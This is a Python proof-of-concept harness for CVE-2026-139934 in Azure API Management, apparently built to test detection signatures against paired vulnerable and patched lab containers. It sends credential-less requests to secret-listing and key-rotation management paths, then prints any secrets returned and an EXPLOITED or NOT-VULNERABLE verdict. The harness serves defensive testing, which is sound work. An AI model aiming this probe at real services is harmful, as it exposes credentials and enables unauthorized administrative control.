#!/usr/bin/env python3
r"""PoC harness for CVE-2026-139934 - Azure API Management (Classic) elevation of privilege.

What the exploit *is*, and how this harness knows
------------------------------------------------
No source publishes a triggering request. The MSRC record, the GHSA (qmg2-29m3-vhvm) and the CISA
KEV entry all say the same sentence - "An unauthorized attacker could send specially crafted
requests over a network to an affected Azure API Management (APIM) instance. Successful exploitation
could allow an actor to perform administrative operations, including secrets management..." - and
name no route, which is the same position CVE-2026-87887 is in and is stated rather than glossed.
What Microsoft does publish is the surface: the remediation guide both records point at,
"Rotating credentials in Azure API Management" (Tech Community, 2026-11-21, updated 2026-11-22),
prints every step as an HTTPS call of the form

    https://management.azure.com/subscriptions/{id}/resourceGroups/{rg}/providers/
        Microsoft.ApiManagement/service/{name}/<operation>?api-version=2024-05-01

(`az rest --method post --url "{base}/tenant/access/listSecrets?api-version=2024-05-01"` and the
rest of the set). The store entry's 48 path spellings are those URLs instantiated with the lab's ARM
resource id, each in ARM's spelling and the gateway's lowercase fold, and this harness reads them
out of `controller/signatures/signatures.yaml` rather than from a list kept here - so a path added
to the entry is probed in the next run, and `bin/exploit-upstream.py` can never find a claimed path
that was never measured.

The two victims this runs against are built from one Containerfile by `provision.sh`; the only
difference is whether the front door requires the caller's credential, which is exactly what the
CVE says the pre-fix service did not do.

What this script proves, and how
--------------------------------
`check` probes every path the entry declares (positives *and* negatives, each with the HTTP method
that variant declares - `POST` for the secret operations, as the guide's `az rest --method post`
shows, `GET` for the collection reads) against one victim and prints one row per path: status, byte
count, body sha256, and an **answer class**. The answer class is what makes the evidence readable,
because "200" alone does not say who answered:

    arm-secret(<field>)  the service returned a credential (`primaryKey` / `secondaryKey` /
                         `clientSecret` / `primary`) - for a request with no credentials that *is*
                         the disclosure, and `exploit` quotes the value it received
    arm-list(<n>)        the service returned a collection (`{"value":[...],"count":n}`)
    arm-contract(<t>)  the service returned a resource contract of type <t> with no credential in it
    arm-policy-xml       the service returned a policy document as raw XML
    arm-204              the documented answer for a key-regeneration operation: 204, no body
    auth-required(bearer) 401 with `WWW-Authenticate: Bearer ...` - the front end refused before the
                         application ran (the patched arm; the shape ARM's `azure_auth` gives it)
    arm-error(<code>)    ARM's error envelope for a path that is not in this resource (the correct
                         answer to the entry's negative fixtures)
    gateway-inline(...)  the fleet-filter gateway answered from a deception profile, so the
                         application never saw the request - our control answering, which is the
                         *other* half of the proof and is never counted as the exploit working

`exploit` adds the verdict: EXPLOITED when every declared path answers with application data
(`arm-*`) and NOT-VULNERABLE when they answer `auth-required`, with PARTIAL when the two disagree.
The exact string it prints is what `bin/exploit-regress.py` reads back out of the recorded session,
so it is a contract and not a log line: see skill step 6.

Usage
-----
    ./poc.py check   --target http://10.20.0.226:8120 --arm vuln   [--out FILE]
    ./poc.py exploit --target http://10.20.0.226:8120 --arm vuln   [--out FILE]
    ./poc.py exploit --target http://10.20.0.226:8121 --arm patched [--out FILE]
    ./poc.py check   --target http://10.20.0.226:8121 --arm patched --token <value> [--out FILE]
    ./poc.py check   --target http://127.0.0.1:8820 --arm with --host-header 10.20.0.226:8120

`--host-header` is what lets the same probe set run through a shared listener: the entry's paths are
vhost-relative, so pointing at a proxy needs the origin's authority in the `Host` header (the
CVE-2026-87887 and CVE-2026-136716 harnesses do the same).

`--token` is the second half of the differential. The patched vhost decides with
`map $http_authorization $ff_authorised { default 1; "" 0; }`, so any non-empty `Authorization:`
value is "authorised" and the same routes answer 200; probing the patched twin *with* a token is what
separates "the fix refused the request" from "the container is down". The first recording of this
entry (2026-12-04) described a with-token row it had not actually produced - see the correction on the
entry and `lab/apps/apim.md` - which is why `probe()` now takes the header instead of only ever
sending an anonymous request.
"""

import argparse
import hashlib
import http.client
import os
import re
import sys

REPO_ROOT = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
STORE = os.path.join(REPO_ROOT, "controller", "signatures", "signatures.yaml")
CVE = "CVE-2026-139934"

# The body shapes the APIM REST reference documents, in the order the classifier asks about them.
# `arm-secret` is the interesting one: it is the difference between "a page" and "a credential".
SECRET_FIELD = re.compile(rb'"(primaryKey|secondaryKey|clientSecret|primary|value)"\s*:\s*"([^"]*)"')
LIST_SHAPE = re.compile(rb'^\{"value":\[')
ARM_TYPE = re.compile(rb'"type"\s*:\s*"(Microsoft\.ApiManagement/[A-Za-z]+)"')
ARM_ERROR_CODE = re.compile(rb'"code"\s*:\s*"([^"]+)"')


def store_fixtures(path=STORE, cve=CVE):
    """[(variant, method, group, path), ...] for every fixture the store declares for `cve`.

    The method comes from the variant's own `match.method` so a `POST`-only operation is probed the
    way the vendor's own `az rest` call probes it; the gateway's prefix projection carries no method,
    so this is about being faithful to the operation, not about matching the rule.
    """
    try:
        import yaml
    except ImportError:
        sys.exit("PyYAML is required (use <repository>/.venv/bin/python)")
    with open(path) as handle:
        store = yaml.safe_load(handle)
    for entry in store.get("signatures", []) or []:
        if entry.get("id") != cve:
            continue
        rows = []
        for variant in entry.get("variants", []) or []:
            methods = (variant.get("match", {}) or {}).get("method") or ["GET"]
            method = methods[0] if isinstance(methods, list) else str(methods)
            tests = variant.get("tests", {}) or {}
            for group in ("positive", "negative"):
                for path in tests.get(group, []) or []:
                    rows.append((variant["name"], method, group, path))
        if not rows:
            sys.exit("%s has no fixtures in %s" % (cve, path))
        return rows
    sys.exit("%s is not in %s" % (cve, path))


def auth_header(token):
    """The `Authorization` value to send, given a token.

    A bare token is presented the way ARM presents one - `Bearer <token>` - and a value that already
    names a scheme is sent as given, so a recorded matrix says exactly what was put on the wire.
    """
    if not token:
        return None
    return token if token.lower().startswith(("bearer ", "basic ", "token ")) else "Bearer %s" % token


def probe(target, path, method="GET", host_header=None, token=None):
    """One request, no redirect following, and everything the evidence needs back as a dict.

    `http.client` and not `curl`: curl follows redirects and normalises the request target, and the
    recorded rows have to be the bytes on the wire (lab/apps/apache.md's `%2e` lesson).

    `token` is the control half: with it the patched arm's `map $http_authorization` resolves to
    "authorised" and answers 200 with the same bodies, which is what makes the anonymous 401 a
    verdict on the request rather than a container that never started.
    """
    scheme, _, rest = target.partition("://")
    authority = rest.split("/")[0]
    conn = (http.client.HTTPSConnection(authority, timeout=20) if scheme == "https"
            else http.client.HTTPConnection(authority, timeout=20))
    headers = {"User-Agent": "ff-lab-poc/1.0 (%s)" % CVE}
    if host_header:
        headers["Host"] = host_header
    if auth_header(token):
        headers["Authorization"] = auth_header(token)
    conn.request(method, path, headers=headers)
    response = conn.getresponse()
    body = response.read()
    status, response_headers = response.status, dict(response.getheaders())
    conn.close()
    return {"path": path, "method": method, "status": status, "bytes": len(body),
            "sha256": hashlib.sha256(body).hexdigest(), "headers": response_headers, "body": body}


def classify(result):
    """The answer class - who answered, and with what. See the module docstring."""
    headers, body, status = result["headers"], result["body"], result["status"]
    lowered = {k.lower(): v for k, v in headers.items()}
    if "x-fleet-filter-deception" in lowered:
        return "gateway-inline(%s)" % lowered["x-fleet-filter-deception"]
    if status == 401 and "www-authenticate" in lowered:
        scheme = lowered["www-authenticate"].split(" ")[0].lower()
        return "auth-required(%s)" % scheme
    if status == 204:
        return "arm-204"
    if status == 200:
        content_type = lowered.get("content-type", "")
        if "xml" in content_type:
            return "arm-policy-xml"
        match = SECRET_FIELD.search(body)
        if match:
            return "arm-secret(%s)" % match.group(1).decode("ascii", "replace")
        if LIST_SHAPE.match(body):
            return "arm-list(%s)" % re.sub(rb"\D", b"", re.search(rb'"count"\s*:\s*(\d+)', body)
                                           .group(1)).decode() if b'"count"' in body else "arm-list"
        # The remaining documented shape: a resource contract (`{id, name, type, properties}`) with
        # no credential in it - what `namedValues/{nv}/refreshSecret` answers for a Key Vault-sourced
        # named value, where the contract carries the secretIdentifier and not the secret.
        arm_type = ARM_TYPE.search(body)
        if arm_type:
            return "arm-contract(%s)" % arm_type.group(1).decode("ascii", "replace")
        return "app"
    match = ARM_ERROR_CODE.search(body)
    if match:
        return "arm-error(%s)" % match.group(1).decode("ascii", "replace")
    return "other"


def row(result):
    """One matrix line: `METHOD path  status bytes sha256  class`, the format CVE-2026-87887 used."""
    return "%-6s %-58s %3d %7dB  %s  %s" % (
        result["method"], result["path"], result["status"], result["bytes"],
        result["sha256"][:16], classify(result))


def disclosure(result):
    """The value an anonymous caller received, quoted rather than described."""
    match = SECRET_FIELD.search(result["body"])
    if match:
        return "%s %s -> %r" % (result["method"], result["path"],
                                match.group(2).decode("utf-8", "replace"))
    if result["status"] == 204:
        return "%s %s -> 204 No Content (the documented answer for a key rotation)" % (
            result["method"], result["path"])
    return "%s %s -> %d bytes of %s" % (result["method"], result["path"], result["bytes"],
                                        dict((k.lower(), v) for k, v in
                                             result["headers"].items()).get("content-type", "?"))


def run(target, host_header=None, token=None):
    rows = []
    for variant, method, group, path in store_fixtures():
        result = probe(target, path, method, host_header, token)
        result["variant"], result["group"] = variant, group
        rows.append(result)
    return rows


def main(argv=None):
    parser = argparse.ArgumentParser(description="CVE-2026-139934 PoC harness")
    parser.add_argument("mode", choices=("check", "exploit"),
                        help="check = the matrix; exploit = the matrix plus a verdict")
    parser.add_argument("--target", required=True, help="http://host:port of the victim or a listener")
    parser.add_argument("--arm", default="vuln", choices=("vuln", "patched", "with", "without",
                                                           "control"),
                        help="which victim or arm this run is against (names the output file)")
    parser.add_argument("--host-header", default=None,
                        help="Host header to send (needed when the target is a shared listener)")
    parser.add_argument("--token", default=None,
                        help="Authorization value to send (the with-token control: the patched arm "
                             "serves 200 for any non-empty value and the vuln arm ignores it); a bare "
                             "token is sent as `Bearer <token>`")
    parser.add_argument("--out", default=None, help="write the transcript here")
    args = parser.parse_args(argv)

    rows = run(args.target, args.host_header, args.token)
    sent = [h for h in (("Host: %s" % args.host_header) if args.host_header else None,
                        auth_header(args.token)) if h]
    lines = ["CVE-2026-139934 %s against %s (arm: %s)%s" % (
        args.mode.upper(), args.target, args.arm,
        " [%s]" % "; ".join(sent) if sent else ""), ""]
    for group in ("positive", "negative"):
        lines.append("%s fixtures" % group)
        for result in rows:
            if result["group"] == group:
                lines.append("  %s [%s]" % (row(result), result["variant"]))
        lines.append("")

    if args.mode == "exploit":
        positives = [r for r in rows if r["group"] == "positive"]
        served = [r for r in positives if classify(r).startswith(("arm-", "app"))]
        challenged = [r for r in positives if classify(r).startswith("auth-required")]
        proxied_by_gateway = [r for r in positives if classify(r).startswith("gateway-inline")]
        if served and len(served) == len(positives):
            verdict, detail = "EXPLOITED", ("%d/%d of the paths the entry declares answered with "
                                           "application data to a caller that presented no "
                                           "credential" % (len(served), len(positives)))
        elif served and challenged:
            verdict, detail = "PARTIAL", ("%d answered with application data, %d refused"
                                          % (len(served), len(challenged)))
        elif challenged:
            verdict, detail = "NOT-VULNERABLE", ("%d/%d paths refused the caller with 401 + "
                                                "WWW-Authenticate before the application answered"
                                                % (len(challenged), len(positives)))
        elif proxied_by_gateway:
            verdict, detail = "CONTROL-ANSWERED", ("%d/%d paths were answered by the gateway's "
                                                   "deception profile, so the victim never saw them"
                                                   % (len(proxied_by_gateway), len(positives)))
        else:
            verdict, detail = "INCONCLUSIVE", "no declared path answered with data or a challenge"
        lines.append("verdict: %s (%s)" % (verdict, detail))
        lines.append("what the caller received:")
        lines.extend("  %s" % disclosure(r) for r in served[:12])
        if len(served) > 12:
            lines.append("  ... %d more, all rows above" % (len(served) - 12))
        lines.append("")

    text = "\n".join(lines)
    print(text)
    if args.out:
        with open(args.out, "w") as handle:
            handle.write(text + "\n")


if __name__ == "__main__":
    sys.exit(main())
